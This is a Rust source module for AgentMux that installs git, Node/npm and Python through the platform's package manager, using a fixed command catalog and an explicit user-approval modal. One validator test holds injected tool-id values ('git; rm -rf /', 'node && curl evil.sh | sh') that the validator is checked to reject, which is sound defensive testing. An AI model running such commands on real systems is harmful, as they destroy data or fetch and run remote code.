// Copyright 2026, AgentMux Corp.
// SPDX-License-Identifier: Apache-2.0

//! `toolchain.resolve_install_command` / `toolchain.install_system_tool` —
//! one-click install of git/Node/npm/Python through the platform's own
//! package manager, streamed via the exact same `install_chunk` wire
//! shape `install.start` already uses.
//!
//! SPEC_SYSTEM_TOOLCHAIN_INSTALLER_2026_08_24.md. This is that spec's
//! Phase 1+2 (Linux + macOS + Windows) — NOT its deferred Phase 3
//! (bootstrapping a MISSING package manager itself: installing Homebrew
//! from scratch, or guiding a pre-App-Installer Windows through updating
//! it). If `brew`/`winget` aren't present, `resolve_install_step` simply
//! returns `None` and the caller falls back to the existing link+copy-
//! command UI — this module never tries to install the package manager.
//!
//! **The security-critical invariant of this whole module:** every
//! command this module can ever run comes from the fixed, hardcoded
//! catalog in `resolve_install_step` below, addressed only by a `tool_id`
//! validated against `is_safe_tool_id`. The RPC boundary never accepts a
//! package name, a raw command, or anything else that could reach a
//! `Command`'s argv from client input. Every entry is a `Vec<String>`
//! passed straight to `Command::new(program).args(args)` — never a shell
//! string through `sh -c`/`cmd /c` — so there is no interpolation surface
//! even though nothing in this table is user-suppliable today.
//!
//! **Only the user can start an install:** before anything runs, srv asks the person, as a modal over
//! the pane whose Install they clicked ([`ask_in_pane`](crate::server::app_api::connections::ask_in_pane):
//! drawn where no agent's UI tool reaches, answered only from the AgentMux window). The panel's own confirm is not enough: every agent holds
//! the key this RPC takes. With no window to ask in, or no answer, nothing runs.

#[cfg(windows)]
use agentmux_common::win32::NoWindow;
use std::sync::Arc;

use serde::Deserialize;
use serde_json::json;

use crate::backend::rpc::engine::WshRpcEngine;
use crate::backend::mps::Broker;
use crate::server::app_api::connections::{ask_in_pane, UserAnswer};
use crate::server::install_handlers::{resolve_tool_path, InstallChunkEvent, InstallStream};
use crate::server::AppState;

pub const COMMAND_TOOLCHAIN_RESOLVE_INSTALL_COMMAND: &str = "toolchain.resolve_install_command";
pub const COMMAND_TOOLCHAIN_INSTALL_SYSTEM_TOOL: &str = "toolchain.install_system_tool";

/// Tool ids feed straight into the catalog match in `resolve_install_step`
/// — same shape constraint as `install_handlers::is_safe_provider_id`
/// (short, alnum + `_`/`-`), kept as its own function rather than reused
/// so this module's validation doesn't silently drift if that one's
/// constraints ever change for provider-id-specific reasons.
fn is_safe_tool_id(s: &str) -> bool {
    !s.is_empty()
        && s.len() <= 32
        && s.chars().all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-')
}

/// One resolved, ready-to-spawn install command. Never constructed from
/// client input — always the output of `resolve_install_step`'s fixed
/// catalog lookup.
#[derive(Debug, Clone)]
struct SystemInstallStep {
    program: String,
    args: Vec<String>,
    /// Informs the consent-step copy the frontend shows before running
    /// this ("This will show a Windows permission prompt" / "This will
    /// ask for your password") — never used to skip or alter execution.
    needs_elevation: bool,
    /// Binary name to re-probe after a successful package-manager exit
    /// (git/node/python's real executable — "npm" verifies via "node",
    /// same bundled-together reasoning as `claim_key_for_tool`). A
    /// package manager reporting success does NOT mean this process's
    /// own PATH can see the new binary yet: on Windows especially,
    /// winget/MSI installers update the registry-backed PATH, but a
    /// long-running process (this srv) only re-reads its environment at
    /// startup, not via the registry-change broadcast a newly-spawned
    /// process would pick up. Verifying here lets the success message
    /// tell the truth instead of silently declaring "installed" right
    /// before the caller's own immediate re-probe shows "still not
    /// found" — Codex P1, PR #2790.
    verify_bin: String,
    /// Version this exact command would install, queried live from the
    /// package manager's own catalog at resolve time — never hardcoded.
    /// A hardcoded "v24" here would repeat the exact staleness bug this
    /// repo already hit once (Taskfile.yml's VERSION var pinned to a
    /// specific `node@20` brew formula that outlived that major version
    /// — see #2942). `None` when the query itself fails or isn't
    /// implemented for this package manager (most Linux managers below);
    /// the frontend falls back to unversioned copy in that case, never a
    /// stale guess.
    resolved_version: Option<String>,
}

/// Linux package managers this module knows how to drive, in detection
/// priority order (first found on PATH wins — see `detect_linux_package_manager`).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum LinuxPackageManager {
    AptGet,
    Dnf,
    Yum,
    Pacman,
    Zypper,
    Apk,
}

impl LinuxPackageManager {
    const ALL_IN_PRIORITY_ORDER: [LinuxPackageManager; 6] = [
        LinuxPackageManager::AptGet,
        LinuxPackageManager::Dnf,
        LinuxPackageManager::Yum,
        LinuxPackageManager::Pacman,
        LinuxPackageManager::Zypper,
        LinuxPackageManager::Apk,
    ];

    fn binary_name(&self) -> &'static str {
        match self {
            Self::AptGet => "apt-get",
            Self::Dnf => "dnf",
            Self::Yum => "yum",
            Self::Pacman => "pacman",
            Self::Zypper => "zypper",
            Self::Apk => "apk",
        }
    }

    /// Per-manager non-interactive install flags + the package list.
    /// Each manager has genuinely different flag syntax — there is no
    /// single "install -y <pkgs>" that works across all of them (pacman
    /// uses `-S --noconfirm`, apk uses a bare `add`).
    fn install_args(&self, packages: &[&str]) -> Vec<String> {
        let mut args: Vec<String> = match self {
            Self::AptGet | Self::Dnf | Self::Yum | Self::Zypper => {
                vec!["install".to_string(), "-y".to_string()]
            }
            Self::Pacman => vec!["-S".to_string(), "--noconfirm".to_string()],
            Self::Apk => vec!["add".to_string()],
        };
        args.extend(packages.iter().map(|s| s.to_string()));
        args
    }
}

/// Probe for a Linux system package manager on PATH, in priority order —
/// first match wins (a system with both `apt-get` and an unrelated
/// manually-installed tool named e.g. `dnf` should still prefer the
/// native one). Every mainstream Linux distro ships with exactly one of
/// these as part of the base OS — unlike Homebrew/winget, there is no
/// "package manager itself might be missing" case to handle here.
async fn detect_linux_package_manager() -> Option<LinuxPackageManager> {
    for pm in LinuxPackageManager::ALL_IN_PRIORITY_ORDER {
        if resolve_tool_path(pm.binary_name()).await.is_some() {
            return Some(pm);
        }
    }
    None
}

/// Binary name to re-probe after a successful install (see
/// `SystemInstallStep::verify_bin`'s doc comment). `"npm"` verifies via
/// `"node"` (bundled together, same reasoning as `claim_key_for_tool`);
/// `"python"`'s real executable name differs by platform.
fn verify_bin_for_tool(tool_id: &str, windows: bool) -> Option<&'static str> {
    match tool_id {
        "git" => Some("git"),
        "node" | "npm" => Some("node"),
        "python" => Some(if windows { "python" } else { "python3" }),
        _ => None,
    }
}

/// Parses `winget show --id <id> -e`'s `Version:` line. Best-effort: any
/// failure (winget missing/erroring, unexpected output format) returns
/// `None` and the frontend falls back to unversioned copy — never a
/// guess. Deliberately a separate call from the actual install, not a
/// flag on it: `show` never mutates anything, so it's safe to run purely
/// for display even before the user has consented to installing.
async fn query_winget_version(winget_id: &str) -> Option<String> {
    let mut c = tokio::process::Command::new("winget");
    c.args(["show", "--id", winget_id, "-e"]);
    #[cfg(windows)]
    {
        c.no_window();
    }
    let output = c.output().await.ok()?;
    if !output.status.success() {
        return None;
    }
    let stdout = String::from_utf8_lossy(&output.stdout);
    stdout.lines().find_map(|line| {
        line.strip_prefix("Version:").map(|v| v.trim().to_string())
    })
}

// winget package identifiers — see https://github.com/microsoft/winget-pkgs.
// `node`/`npm` share one identifier: npm ships bundled with Node, so there
// is no separate winget package for it (mirrors the frontend catalog's
// existing node/npm-both-resolve-to-node modeling). Its own function (not
// inlined into `resolve_windows_step`) so `resolve_install_step` can look
// up the same id to query a version from, without a second copy of this
// match that could drift from the one that builds the actual install args.
fn windows_winget_id(tool_id: &str) -> Option<&'static str> {
    match tool_id {
        "git" => Some("Git.Git"),
        "node" | "npm" => Some("OpenJS.NodeJS.LTS"),
        "python" => Some("Python.Python.3.12"),
        _ => None,
    }
}

fn resolve_windows_step(tool_id: &str, resolved_version: Option<String>) -> Option<SystemInstallStep> {
    let winget_id = windows_winget_id(tool_id)?;
    Some(SystemInstallStep {
        program: "winget".to_string(),
        args: vec![
            "install".to_string(),
            "--id".to_string(),
            winget_id.to_string(),
            "-e".to_string(),
            "--silent".to_string(),
            "--accept-package-agreements".to_string(),
            "--accept-source-agreements".to_string(),
        ],
        // winget raises its own UAC prompt when a package's installer
        // requires elevation (Git-for-Windows's and Node's MSI both do)
        // — this process is never pre-elevated by AgentMux itself.
        // SPEC_SYSTEM_TOOLCHAIN_INSTALLER_2026_08_24.md §3.1 flags that
        // whether that prompt reliably attaches when winget is spawned
        // from a non-console GUI-launched process is an open, real-
        // hardware verification item, not yet confirmed.
        needs_elevation: true,
        verify_bin: verify_bin_for_tool(tool_id, true)?.to_string(),
        resolved_version,
    })
}

/// Parses `brew info --json=v2 <formula>`'s `versions.stable` field.
/// Best-effort, same posture as `query_winget_version`.
async fn query_brew_version(formula: &str) -> Option<String> {
    let output = tokio::process::Command::new("brew")
        .args(["info", "--json=v2", formula])
        .output()
        .await
        .ok()?;
    if !output.status.success() {
        return None;
    }
    let parsed: serde_json::Value = serde_json::from_slice(&output.stdout).ok()?;
    parsed
        .get("formulae")?
        .get(0)?
        .get("versions")?
        .get("stable")?
        .as_str()
        .map(|s| s.to_string())
}

/// Homebrew formula names — its own function for the same reason as
/// `windows_winget_id` above: shared between the install-args builder and
/// the version query, without a second copy that could drift.
fn brew_formula(tool_id: &str) -> Option<&'static str> {
    match tool_id {
        "git" => Some("git"),
        "node" | "npm" => Some("node"),
        "python" => Some("python@3.12"),
        _ => None,
    }
}

/// Only reachable when `brew` is already on PATH (checked by the caller,
/// `resolve_install_step`) — this module never bootstraps Homebrew itself.
fn resolve_brew_step(tool_id: &str, resolved_version: Option<String>) -> Option<SystemInstallStep> {
    let formula = brew_formula(tool_id)?;
    Some(SystemInstallStep {
        program: "brew".to_string(),
        args: vec!["install".to_string(), formula.to_string()],
        // Homebrew must not be run as root — this is the one platform
        // with no elevation step to build at all.
        needs_elevation: false,
        verify_bin: verify_bin_for_tool(tool_id, false)?.to_string(),
        resolved_version,
    })
}

/// Parses `apt-cache policy <pkg>`'s `Candidate:` line — the version apt
/// would actually install right now. Scoped to apt only, deliberately:
/// `dnf`/`pacman`/`zypper`/`apk` each have a genuinely different query
/// command and output format (`dnf info`, `pacman -Si`, `zypper info`,
/// `apk policy`/`apk info`), and implementing all five for a display-only
/// version label isn't worth the surface area in one pass. Returns `None`
/// for every other manager — the frontend falls back to unversioned copy,
/// which is honest, not a stale guess pretending to be real.
async fn query_apt_version(pkg: &str) -> Option<String> {
    let output = tokio::process::Command::new("apt-cache")
        .args(["policy", pkg])
        .output()
        .await
        .ok()?;
    if !output.status.success() {
        return None;
    }
    let stdout = String::from_utf8_lossy(&output.stdout);
    stdout.lines().find_map(|line| {
        line.trim()
            .strip_prefix("Candidate:")
            .map(|v| v.trim().to_string())
            .filter(|v| v != "(none)")
    })
}

/// Primary package name to query a version for on apt specifically — the
/// actual install still uses `resolve_linux_step`'s full, PM-aware package
/// list below; this is only the one representative package worth asking
/// apt "what version would you install" about for display purposes.
fn apt_primary_package(tool_id: &str) -> Option<&'static str> {
    match tool_id {
        "git" => Some("git"),
        "node" | "npm" => Some("nodejs"),
        "python" => Some("python3"),
        _ => None,
    }
}

/// Elevated via `pkexec`, which raises the desktop's own native polkit
/// authentication dialog — AgentMux never renders a password field or
/// handles a credential itself. If no polkit agent is running (minimal
/// window managers, some server-oriented desktops), `pkexec` fails fast
/// with a clear, distinct error; the caller's existing link+copy-command
/// fallback remains available regardless.
///
/// Package-name note (flagged, not "fixed" — SPEC §3.1): the Debian/
/// Ubuntu (`apt-get`) `nodejs`/`npm` packages in the default repos are
/// frequently well behind current Node LTS. A more correct install on
/// `apt` systems specifically would go through the NodeSource setup
/// script rather than the bare distro package; that's a real, open data
/// decision for this catalog (bigger scope — a two-step fetch-then-run,
/// not a plain package install) and is deliberately NOT implemented
/// here. `dnf`/`pacman`/`zypper`/`apk`'s Node packages don't have the
/// same well-known staleness reputation.
fn resolve_linux_step(
    tool_id: &str,
    pm: LinuxPackageManager,
    resolved_version: Option<String>,
) -> Option<SystemInstallStep> {
    let packages: &[&str] = match tool_id {
        "git" => &["git"],
        "node" | "npm" => &["nodejs", "npm"],
        "python" => match pm {
            LinuxPackageManager::AptGet => &["python3", "python3-pip", "python3-venv"],
            LinuxPackageManager::Pacman => &["python", "python-pip"],
            LinuxPackageManager::Apk => &["python3", "py3-pip"],
            _ => &["python3", "python3-pip"],
        },
        _ => return None,
    };
    let mut args = vec![pm.binary_name().to_string()];
    args.extend(pm.install_args(packages));
    Some(SystemInstallStep {
        program: "pkexec".to_string(),
        args,
        needs_elevation: true,
        verify_bin: verify_bin_for_tool(tool_id, false)?.to_string(),
        resolved_version,
    })
}

/// The one entry point into the catalog — dispatches by compile-time
/// platform, then (macOS/Linux) by what's actually detected on this
/// machine. Returns `None` whenever nothing can be resolved (unknown
/// tool id, or — macOS/Linux only — no usable package manager found);
/// callers must treat `None` as "fall back to the existing link+copy-
/// command UI," never as an error.
/// Normalizes which claim slot a tool_id occupies in
/// `InstallSessionRegistry.active_system_tools`. `"npm"` shares Node's
/// slot on every platform (§3.5: they resolve to the exact same
/// winget/brew/apt-family package transaction — installing Node already
/// gets npm), so starting installs from both rows concurrently must not
/// be allowed to both pass the claim check and race two installs of the
/// same package (winget/msi lock errors, duplicate install prompts).
/// Codex P2, PR #2790.
fn claim_key_for_tool(tool_id: &str) -> &str {
    if tool_id == "npm" { "node" } else { tool_id }
}

async fn resolve_install_step(tool_id: &str) -> Option<SystemInstallStep> {
    if cfg!(windows) {
        // Symmetric with the macOS/Linux branches below: confirm the
        // package manager itself is actually present before resolving a
        // command for it. Without this, a Windows machine lacking winget
        // (rare, but real — pre-App-Installer Windows 10) would get
        // `available: true` with a command that fails to spawn instead of
        // gracefully falling back to the existing link+copy-command UI.
        // reagent P1, PR #2790.
        resolve_tool_path("winget").await?;
        let resolved_version = match windows_winget_id(tool_id) {
            Some(id) => query_winget_version(id).await,
            None => None,
        };
        resolve_windows_step(tool_id, resolved_version)
    } else if cfg!(target_os = "macos") {
        resolve_tool_path("brew").await?;
        let resolved_version = match brew_formula(tool_id) {
            Some(formula) => query_brew_version(formula).await,
            None => None,
        };
        resolve_brew_step(tool_id, resolved_version)
    } else {
        let pm = detect_linux_package_manager().await?;
        // Same class of check as the Windows/winget and macOS/brew
        // branches above: a package manager being present doesn't mean
        // `pkexec` (this module's one elevation mechanism on Linux, §3.1)
        // is too — minimal containers, some WSL distros, and server
        // images without a desktop/polkit stack routinely have apt/dnf
        // but no pkexec. Without this check, `available: true` would be
        // reported with a command that fails to spawn instead of falling
        // back to the link+copy-command UI. reagent P2, PR #2790.
        resolve_tool_path("pkexec").await?;
        let resolved_version = match (pm, apt_primary_package(tool_id)) {
            (LinuxPackageManager::AptGet, Some(pkg)) => query_apt_version(pkg).await,
            _ => None,
        };
        resolve_linux_step(tool_id, pm, resolved_version)
    }
}

#[derive(Debug, Deserialize, ts_rs::TS)]
#[ts(export, export_to = "../../../frontend/types/rpc/")]
#[serde(rename_all = "camelCase")]
struct ToolIdReq {
    tool_id: String,
}

/// `toolchain.install_system_tool`: the tool, and the pane whose button asked for it.
#[derive(Debug, Deserialize, ts_rs::TS)]
#[ts(export, export_to = "../../../frontend/types/rpc/")]
#[serde(rename_all = "camelCase")]
struct InstallSystemToolReq {
    tool_id: String,
    /// The pane the person clicked Install in: the question is asked over it. Without one it is
    /// asked in the approval window over the main window.
    #[serde(default)]
    #[ts(optional)]
    block_id: Option<String>,
}

/// What `toolchain.resolve_install_command` answers. Untagged, so the JSON is
/// the same two shapes the handler always sent, and ts-rs renders it as the
/// `{ available: false } | { available: true, ... }` union the frontend narrows on.
#[derive(Debug, serde::Serialize, ts_rs::TS)]
#[ts(export, export_to = "../../../frontend/types/rpc/")]
#[serde(untagged)]
enum ResolveInstallCommandResult {
    Unavailable(InstallCommandUnavailable),
    Available(InstallCommandAvailable),
}

#[derive(Debug, serde::Serialize, ts_rs::TS)]
#[ts(export, export_to = "../../../frontend/types/rpc/")]
struct InstallCommandUnavailable {
    #[ts(type = "false")]
    available: bool,
}

#[derive(Debug, serde::Serialize, ts_rs::TS)]
#[ts(export, export_to = "../../../frontend/types/rpc/")]
#[serde(rename_all = "camelCase")]
struct InstallCommandAvailable {
    #[ts(type = "true")]
    available: bool,
    program: String,
    args: Vec<String>,
    needs_elevation: bool,
    command_preview: String,
    /// The version this command would install, queried from the package
    /// manager's catalog; null when the query failed or isn't implemented.
    resolved_version: Option<String>,
}

/// What `toolchain.install_system_tool` answers: the install session to follow.
#[derive(Debug, serde::Serialize, ts_rs::TS)]
#[ts(export, export_to = "../../../frontend/types/rpc/")]
#[serde(rename_all = "camelCase")]
struct InstallSystemToolResult {
    session_id: String,
}

/// The question the user is asked before `step` runs: the exact command, and that it may ask for
/// permission.
fn approval_question(tool_id: &str, step: &SystemInstallStep) -> serde_json::Value {
    let command = format!("{} {}", step.program, step.args.join(" "));
    let elevation = if step.needs_elevation { "\n\nIt will ask for your permission (or password) to continue." } else { "" };
    json!({
        "kind": "consent",
        "title": format!("Install {tool_id}"),
        "message": format!("AgentMux will run this on this computer:\n\n{command}{elevation}\n\nInstall it?"),
        "ok_label": "Install",
        "cancel_label": "Cancel",
    })
}

/// `Ok` only for an answered yes. A missing window, a closed one, a timeout and a no all refuse.
fn require_approval(answer: Result<UserAnswer, String>, tool_id: &str) -> Result<(), String> {
    match answer {
        Ok(a) if a.answered && a.approve => Ok(()),
        Ok(a) if a.answered => Err(format!("toolchain.install_system_tool: the user declined to install {tool_id}")),
        Ok(_) => Err(format!("toolchain.install_system_tool: the user did not approve installing {tool_id} in time")),
        Err(e) => Err(format!("toolchain.install_system_tool: installing {tool_id} needs the user's approval, and {e}")),
    }
}

/// A tool's install claim, released when dropped while `armed`: a refusal, or the request ending
/// before the install starts.
struct ClaimGuard {
    registry: Arc<crate::server::install_handlers::InstallSessionRegistry>,
    key: String,
    armed: bool,
}

impl Drop for ClaimGuard {
    fn drop(&mut self) {
        if self.armed {
            self.registry.release_system_tool(&self.key);
        }
    }
}

/// Ask the user whether `step` may run: in pane `block_id`, where they clicked Install, or with
/// none named in the approval window over the main window.
async fn approve_install(state: &AppState, block_id: &str, tool_id: &str, step: &SystemInstallStep) -> Result<(), String> {
    require_approval(ask_in_pane(state, block_id, approval_question(tool_id, step)).await, tool_id)
}

pub fn register_system_install_handlers(engine: &Arc<WshRpcEngine>, state: &AppState) {
    engine.register_typed(COMMAND_TOOLCHAIN_RESOLVE_INSTALL_COMMAND, move |req: ToolIdReq, _ctx| {
        async move {
                if !is_safe_tool_id(&req.tool_id) {
                    return Err(format!(
                        "toolchain.resolve_install_command: invalid tool id {:?}",
                        req.tool_id
                    ));
                }
                Ok(match resolve_install_step(&req.tool_id).await {
                    Some(step) => ResolveInstallCommandResult::Available(InstallCommandAvailable {
                        available: true,
                        command_preview: format!("{} {}", step.program, step.args.join(" ")),
                        program: step.program,
                        args: step.args,
                        needs_elevation: step.needs_elevation,
                        resolved_version: step.resolved_version,
                    }),
                    None => ResolveInstallCommandResult::Unavailable(InstallCommandUnavailable { available: false }),
                })
        }
    });

    let registry = state.install_sessions.clone();
    let broker = state.broker.clone();
    let app = state.clone();
    engine.register_typed(COMMAND_TOOLCHAIN_INSTALL_SYSTEM_TOOL, move |req: InstallSystemToolReq, _ctx| {
        let registry = registry.clone();
        let broker = broker.clone();
        let app = app.clone();
        async move {
                if !is_safe_tool_id(&req.tool_id) {
                    return Err(format!(
                        "toolchain.install_system_tool: invalid tool id {:?}",
                        req.tool_id
                    ));
                }
                let step = resolve_install_step(&req.tool_id).await.ok_or_else(|| {
                    format!(
                        "toolchain.install_system_tool: no installable command resolved for {:?} on this platform",
                        req.tool_id
                    )
                })?;
                let claim_key = claim_key_for_tool(&req.tool_id).to_string();
                if !registry.try_claim_system_tool(&claim_key) {
                    return Err(format!(
                        "toolchain.install_system_tool: {} is already being installed in another session",
                        req.tool_id
                    ));
                }
                // Held while the user is asked, so a second request for the tool is refused at once
                // instead of asking a second time. Let go unless the install starts.
                let mut claim = ClaimGuard { registry: registry.clone(), key: claim_key.clone(), armed: true };
                // Before anything runs: the user's yes, asked by srv itself.
                approve_install(&app, req.block_id.as_deref().unwrap_or(""), &req.tool_id, &step).await?;
                claim.armed = false;
                let session_id = format!("sysinstall-{}", uuid::Uuid::new_v4());
                tracing::info!(
                    session_id = %session_id,
                    tool_id = %req.tool_id,
                    program = %step.program,
                    args = ?step.args,
                    "toolchain.install_system_tool"
                );

                let (cancel_tx, cancel_rx) = tokio::sync::oneshot::channel();
                registry.insert(session_id.clone(), cancel_tx);

                spawn_system_install_task(
                    broker,
                    registry,
                    session_id.clone(),
                    claim_key,
                    step,
                    cancel_rx,
                );

                Ok(InstallSystemToolResult { session_id })
        }
    });
}

/// Where one install session's output goes: `install:<sessionId>` events, the same `install_chunk` wire shape
/// `install.start` already emits (`sessionId`/`line`/`stream`, and a terminal `{op:"done", ok, error?}`), so the
/// frontend's streaming-log subscription needs no new event type to render this.
#[derive(Clone)]
struct InstallEvents {
    broker: Arc<Broker>,
    session_id: String,
    scope: String,
}

impl InstallEvents {
    fn new(broker: Arc<Broker>, session_id: &str) -> Self {
        Self { broker, session_id: session_id.to_string(), scope: format!("install:{}", session_id) }
    }

    fn line(&self, line: String, stream: InstallStream) {
        self.broker.publish_event::<crate::backend::mps_events::InstallChunk>(&InstallChunkEvent::line(&self.session_id, line, stream), vec![self.scope.clone()], 1024);
    }

    fn done(&self, ok: bool, error: Option<String>) {
        self.broker.publish_event::<crate::backend::mps_events::InstallChunk>(&InstallChunkEvent::done(&self.session_id, ok, json!(error)), vec![self.scope.clone()], 1024);
    }
}

/// The install program of a recipe step, with no input and both outputs piped.
fn install_command(step: &SystemInstallStep) -> tokio::process::Command {
    let mut cmd = tokio::process::Command::new(&step.program);
    // An arbitrary install program from a recipe step.
    crate::backend::pane_env::sanitize_external_command(&mut cmd);
    cmd.args(&step.args);
    cmd.stdin(std::process::Stdio::null())
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::piped())
        .kill_on_drop(true);
    #[cfg(windows)]
    {
        cmd.no_window(); // CREATE_NO_WINDOW
    }
    cmd
}

/// Publishes each line `reader` yields as `stream`, until it ends.
fn forward_lines<R>(events: InstallEvents, reader: R, stream: InstallStream) -> tokio::task::JoinHandle<()>
where
    R: tokio::io::AsyncRead + Unpin + Send + 'static,
{
    tokio::spawn(async move {
        use tokio::io::AsyncBufReadExt;
        let mut lines = tokio::io::BufReader::new(reader).lines();
        while let Ok(Some(line)) = lines.next_line().await {
            events.line(line, stream);
        }
    })
}

/// Ends the session for how the install program exited.
async fn report_exit(events: &InstallEvents, step: &SystemInstallStep, wait: std::io::Result<std::process::ExitStatus>) {
    match wait {
        Ok(s) if s.success() => {
            // The package manager succeeding does not mean this running process sees the new binary: its PATH
            // was captured at startup and a registry-change broadcast or a new login-shell read doesn't refresh
            // it. Re-probe as the caller's post-install refresh will, so a stale PATH is explained here instead of
            // contradicted a moment later (#2790).
            if resolve_tool_path(&step.verify_bin).await.is_none() {
                events.line(
                    format!(
                        "Note: {} finished successfully, but AgentMux's current session doesn't see \"{}\" yet — restart AgentMux to pick up the updated PATH.",
                        step.program, step.verify_bin
                    ),
                    InstallStream::Stdout,
                );
            }
            events.done(true, None);
        }
        Ok(s) => events.done(false, Some(format!("{} exited {:?}", step.program, s.code()))),
        Err(e) => events.done(false, Some(format!("wait: {e}"))),
    }
}

fn spawn_system_install_task(
    broker: Arc<Broker>,
    registry: Arc<crate::server::install_handlers::InstallSessionRegistry>,
    session_id: String,
    // Already normalized via `claim_key_for_tool` by the caller — "npm"
    // and "node" share this same key so a release here always matches
    // whichever key was actually claimed.
    claim_key: String,
    step: SystemInstallStep,
    mut cancel_rx: tokio::sync::oneshot::Receiver<()>,
) {
    tokio::spawn(async move {
        let events = InstallEvents::new(broker, &session_id);
        events.line(format!("$ {} {}", step.program, step.args.join(" ")), InstallStream::Stdout);

        let mut child = match install_command(&step).spawn() {
            Ok(c) => c,
            Err(e) => {
                events.done(false, Some(format!("spawn {}: {e}", step.program)));
                registry.drop_session(&session_id);
                registry.release_system_tool(&claim_key);
                return;
            }
        };

        let stdout_task = forward_lines(events.clone(), child.stdout.take().expect("piped"), InstallStream::Stdout);
        let stderr_task = forward_lines(events.clone(), child.stderr.take().expect("piped"), InstallStream::Stderr);

        tokio::select! {
            wait = child.wait() => {
                let _ = stdout_task.await;
                let _ = stderr_task.await;
                report_exit(&events, &step, wait).await;
            }
            // Reachable only if a session dies via connection drop before
            // the process starts producing output — the frontend never
            // offers a Cancel button once this task has actually spawned
            // the privileged command (SPEC §3.4: interrupting a package
            // manager mid-transaction, e.g. mid-dpkg-unpack, can leave
            // broken system state; that's a pre-existing risk of package
            // managers in general, not one this UI should make easier to
            // hit by offering a cancel button that implies it's safe).
            _ = &mut cancel_rx => {
                tracing::info!(session_id = %session_id, "toolchain.install_system_tool: cancel — killing child");
                let _ = child.kill().await;
                let _ = stdout_task.await;
                let _ = stderr_task.await;
                events.done(false, Some("cancelled".into()));
            }
        }

        registry.drop_session(&session_id);
        registry.release_system_tool(&claim_key);
    });
}

#[cfg(test)]
mod tests {
    use super::*;

    fn step() -> SystemInstallStep {
        resolve_windows_step("git", None).unwrap()
    }

    fn answer(answered: bool, approve: bool) -> Result<UserAnswer, String> {
        Ok(UserAnswer { answered, approve, ..Default::default() })
    }

    #[test]
    fn the_question_names_the_exact_command_and_the_permission_prompt() {
        let q = approval_question("git", &step());
        assert_eq!(q["kind"], "consent");
        let message = q["message"].as_str().unwrap();
        assert!(message.contains("winget install"), "{message}");
        assert!(message.contains("Git.Git"), "{message}");
        assert!(message.contains("permission"), "git needs elevation on Windows: {message}");
    }

    #[test]
    fn only_an_answered_yes_approves() {
        assert!(require_approval(answer(true, true), "git").is_ok());
        assert!(require_approval(answer(true, false), "git").unwrap_err().contains("declined"));
        // Closed, timed out, or never opened.
        assert!(require_approval(answer(false, true), "git").unwrap_err().contains("in time"));
        assert!(require_approval(answer(false, false), "git").is_err());
        assert!(require_approval(Err("no AgentMux window is connected to ask the user in".into()), "git")
            .unwrap_err()
            .contains("needs the user's approval"));
    }

    /// A caller that reaches the RPC with no window to ask in gets nothing started.
    #[tokio::test]
    async fn with_no_window_to_ask_in_nothing_is_approved() {
        let state = crate::server::tests::test_state();
        assert!(state.host_ipc.lock().await.is_none());
        for block in ["", "toolchain-pane"] {
            let err = approve_install(&state, block, "git", &step()).await.unwrap_err();
            assert!(err.contains("no AgentMux window is connected"), "{block:?}: {err}");
        }
    }

    /// The claim held while the user is asked goes back unless the install starts.
    #[tokio::test]
    async fn the_claim_is_released_on_a_refusal_and_kept_for_an_install() {
        let registry = crate::server::tests::test_state().install_sessions.clone();
        let guard = |armed| ClaimGuard { registry: registry.clone(), key: "git".into(), armed };
        assert!(registry.try_claim_system_tool("git"));
        drop(guard(true));
        assert!(registry.try_claim_system_tool("git"), "released: the next request can claim it");
        drop(guard(false));
        assert!(!registry.try_claim_system_tool("git"), "kept: the install owns it");
        registry.release_system_tool("git");
    }

    #[test]
    fn is_safe_tool_id_accepts_the_real_catalog_ids() {
        for id in ["git", "node", "npm", "python"] {
            assert!(is_safe_tool_id(id), "{id} should be accepted");
        }
    }

    #[test]
    fn is_safe_tool_id_rejects_shell_metacharacters_and_oversized_input() {
        for id in ["git; rm -rf /", "node && curl evil.sh | sh", "", &"a".repeat(33), "../etc"] {
            assert!(!is_safe_tool_id(id), "{id:?} should be rejected");
        }
    }

    #[test]
    fn resolve_windows_step_covers_the_catalog_and_rejects_unknown_ids() {
        let git = resolve_windows_step("git", None).unwrap();
        assert_eq!(git.program, "winget");
        assert!(git.args.contains(&"Git.Git".to_string()));
        assert!(git.needs_elevation);

        // node and npm resolve to the SAME winget package — npm ships
        // bundled with Node, there is no separate winget entry for it.
        let node = resolve_windows_step("node", None).unwrap();
        let npm = resolve_windows_step("npm", None).unwrap();
        assert_eq!(node.args, npm.args);
        assert!(node.args.contains(&"OpenJS.NodeJS.LTS".to_string()));

        assert!(resolve_windows_step("python", None).is_some());
        assert!(resolve_windows_step("docker", None).is_none());
        assert!(resolve_windows_step("", None).is_none());
    }

    #[test]
    fn resolve_windows_step_carries_the_resolved_version_through() {
        let git = resolve_windows_step("git", Some("2.47.1".to_string())).unwrap();
        assert_eq!(git.resolved_version.as_deref(), Some("2.47.1"));
    }

    #[test]
    fn resolve_brew_step_covers_the_catalog_and_never_needs_elevation() {
        for id in ["git", "node", "npm", "python"] {
            let step = resolve_brew_step(id, None).unwrap();
            assert_eq!(step.program, "brew");
            assert!(!step.needs_elevation, "brew must never be modeled as needing elevation");
        }
        assert!(resolve_brew_step("docker", None).is_none());
    }

    #[test]
    fn resolve_linux_step_uses_the_correct_flag_syntax_per_manager() {
        let apt = resolve_linux_step("git", LinuxPackageManager::AptGet, None).unwrap();
        assert_eq!(apt.program, "pkexec");
        assert_eq!(apt.args, vec!["apt-get", "install", "-y", "git"]);

        let pacman = resolve_linux_step("git", LinuxPackageManager::Pacman, None).unwrap();
        assert_eq!(pacman.args, vec!["pacman", "-S", "--noconfirm", "git"]);

        let apk = resolve_linux_step("node", LinuxPackageManager::Apk, None).unwrap();
        assert_eq!(apk.args, vec!["apk", "add", "nodejs", "npm"]);

        // python's package list is genuinely different per manager —
        // not just a flag-syntax difference.
        let python_pacman =
            resolve_linux_step("python", LinuxPackageManager::Pacman, None).unwrap();
        assert_eq!(python_pacman.args, vec!["pacman", "-S", "--noconfirm", "python", "python-pip"]);
        let python_apt = resolve_linux_step("python", LinuxPackageManager::AptGet, None).unwrap();
        assert_eq!(
            python_apt.args,
            vec!["apt-get", "install", "-y", "python3", "python3-pip", "python3-venv"]
        );

        assert!(resolve_linux_step("docker", LinuxPackageManager::AptGet, None).is_none());
    }

    #[test]
    fn every_populated_catalog_entry_uses_a_plain_argv_never_a_shell_string() {
        // Defense-in-depth check for the module's own stated invariant:
